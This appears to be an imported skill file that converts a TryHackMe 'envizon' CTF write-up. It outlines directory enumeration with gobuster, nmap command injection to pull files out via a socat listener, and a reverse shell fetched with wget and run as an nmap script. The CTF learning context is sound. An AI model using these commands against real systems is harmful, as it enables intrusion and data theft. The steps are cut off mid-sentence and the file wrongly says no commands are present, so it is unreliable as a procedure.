---
id: challenge-tryhackme-envizon-write-up-suraj-dadral-bac0b7
name: TryHackMe envizon Write-up – Suraj Dadral
description: > Source: https://surajdadral.wordpress.com/2020/11/29/tryhackme-envizon/ Attacking the pentesters Link: <https://tryhackme.com/room/envizon>
category: web
triggers: [tryhackme envizon write-up suraj dadral, tryhackme, web, envizon, write-up, suraj, dadral]
tools: [curl]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: url-writeups-2026-12-03-c543e01dc3e8
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# TryHackMe envizon Write-up – Suraj Dadral

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `url-writeups-2026-12-03-c543e01dc3e8.json` (`TECH-0F214B4EBD8678B8`)
**Source validation:** `imported`

## When to use

- TryHackMe envizon Write-up – Suraj Dadral
- TryHackMe
- web

## Steps

### 1. Task 1 – Targeting a modern web application

As stated in room, the server is running an instance of open source software envizon and link for that specific version is given: <https://gitlab.com/evait-security/envizon_thm> First, to find on which port the application is running, check README.md at above link. And it is stated in room: “Currently a note function is under development”, so we will be focusing on exploiting notes functionality of envizon.

**Expected:** Section objective confirmed; continue to the next documented step.

### 2. What password is used by the current envizon instance?

So, we can first check in which directory notes is present. For this, you can either use gobuster to enumerate directories: gobuster dir -k -u https://10.10.243.226:3000 -w /usr/share/dirbuster/wordlists/directory-list-2.3-small.txt 2>/dev/null OR check controller section of envizon source code: <https://gitlab.com/evait-security/envizon_thm/-/tree/master/app/controllers> In ruby on rails, contoller file name format is – <controller_name>_controller.rb And there is a controller for notes present there with file name: notes_controller.rb Thus, notes are hosted at: <https://10.10.243.226:3000/notes> But visiting this from browser redirects to login page. Lets dive into this further. To check i

**Expected:** Section objective confirmed; continue to the next documented step.

### 3. local.txt

As per hint given in room: “Vulnerability Types: Unrestricted file upload, Full path disclosure (optional), Command injection” Lets try to exploit Command injection vulnerability. We know that envizon is used to perform nmap scan and we can pass custom arguments to that: <https://10.10.243.226:3000/scans> So, look into GTFOBins for nmap exploits: <https://gtfobins.github.io/gtfobins/nmap/#file-upload> We can use this to get file from server to our local system. So, lets start stream server listener on our system using socat. socat -v tcp-listen:8080,reuseaddr,fork gopen:/home/blank/thm/envizon/local.txt,seek-end=0,append And execute `nmap` command through envizon server: <https://10.10.243.2

**Expected:** Section objective confirmed; continue to the next documented step.

### 4. root.txt

As per hint: “We always backup our stuff” To enumerate for backup directory on server, lets try to first get a reverse shell to server using nmap script argument. First we need a reverse shell scripted in lua language following nmap scripting guidelines: <https://nmap.org/book/nse.html> You can get a reverse shell script from here: <https://github.com/SurajDadral/nmap-reverse-shell/blob/main/reverse_shell.nse> Put reverse shell to a file reverse_shell.nse on your system wget 'https://raw.githubusercontent.com/SurajDadral/nmap-reverse-shell/main/reverse_shell.nse' Now, serve the directory containing reverse shell script through a php web server to put it on envizon server. blank😎noip:~/thm/en

**Expected:** Section objective confirmed; continue to the next documented step.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
